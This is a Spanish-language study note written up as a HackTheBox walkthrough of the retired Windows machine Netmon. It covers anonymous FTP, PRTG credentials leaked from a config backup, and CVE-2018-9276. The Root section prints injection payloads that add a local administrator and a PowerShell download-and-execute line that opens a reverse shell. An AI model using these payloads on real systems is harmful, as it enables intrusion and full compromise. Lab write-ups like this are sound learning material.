---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Netmon"
formato: máquina
leido: 
aliases:
  - HTB Netmon
  - Netmon
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-netmon

## De qué va

Máquina **Netmon** de HackTheBox (Windows, Fácil, retirada). Cadena **FTP anónimo → SYSTEM**: un FTP anónimo con la raíz en `C:\` filtra un backup de config de **PRTG** con credenciales, y el privesc es **CVE-2018-9276** (RCE autenticado en PRTG, que corre como SYSTEM).

## Cadena en una línea

`nmap` → **FTP anónimo** con raíz en `C:\` → `user.txt` en `Public\Documents` + `PRTG Configuration.old.bak` en `C:\ProgramData\Paessler` con `prtgadmin:PrTg@dmin2018` → la pass real sigue el patrón del año: `PrTg@dmin2019` → panel PRTG 18.1.37 → **CVE-2018-9276**: RCE por una *notification "Execute Program"* → PRTG corre como **SYSTEM** → `root.txt`.

## Foothold — FTP anónimo → config de PRTG

> **Técnica:** [[MOC - Servicios de red]] · [[FTP - matriz de referencia]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] (secretos en backups)
>
> 1. `nmap` → **21 (FTP anónimo)** y 80 (**PRTG Network Monitor**). El FTP tiene la raíz en `C:\` completo.
> 2. En `C:\ProgramData\Paessler` hay `PRTG Configuration.old.bak` (los `.bak` guardan secretos viejos pero válidos) → `prtgadmin:PrTg@dmin2018`.
> 3. La pass falla, pero el año delata el patrón: **`PrTg@dmin2019`** entra como admin de PRTG.

^foothold

## Root — CVE-2018-9276 (PRTG RCE)

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[CVE-2018-9276 - PRTG RCE]] · [[Traer herramientas al objetivo]]
>
> 1. PRTG **18.1.37** → **CVE-2018-9276**: el campo de *Execute Program* de una notificación inyecta comandos. PRTG corre como **SYSTEM**.
> 2. **Opción A (ruidosa):** crear un admin local y entrar con `psexec`:
>    ```
>    abc.txt | net user htb abc123! /add ; net localgroup administrators htb /add
>    ```
> 3. **Opción B (OPSEC):** reverse shell en memoria. La web HTML-codifica caracteres, así que uso `powershell -enc` con el comando en **UTF-16LE + base64**:
>    ```bash
>    echo -n "IEX(new-object net.webclient).downloadstring('http://10.10.14.x/Invoke-PowerShellTcp.ps1')" | iconv -t UTF-16LE | base64 -w0
>    ```
>    ```
>    abc.txt | powershell -enc <payload_base64>
>    ```
> 4. **Confirma:** shell como `nt authority\system`; ambas flags.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[FTP - matriz de referencia]] · [[Traer herramientas al objetivo]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-netmon`)
- [ ] Candidato a zettel: **CVE-2018-9276** — RCE autenticado en PRTG por el campo *Execute Program* de notificaciones; crítico porque el servicio es SYSTEM. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Command injection evasión - matriz de referencia]]`): **`powershell -enc` con UTF-16LE+base64** para evadir HTML-encoding de un campo web.

## Notas

FTP anónimo con la raíz en `C:\` es lectura de todo el disco — el backup `.old.bak` de PRTG guarda el secreto. Dos lecciones: **los `.bak`/`.old` conservan credenciales** (y si rotaron, el patrón del año las revela), y un servicio que corre como **SYSTEM** vuelve cualquier RCE autenticado en compromiso total.
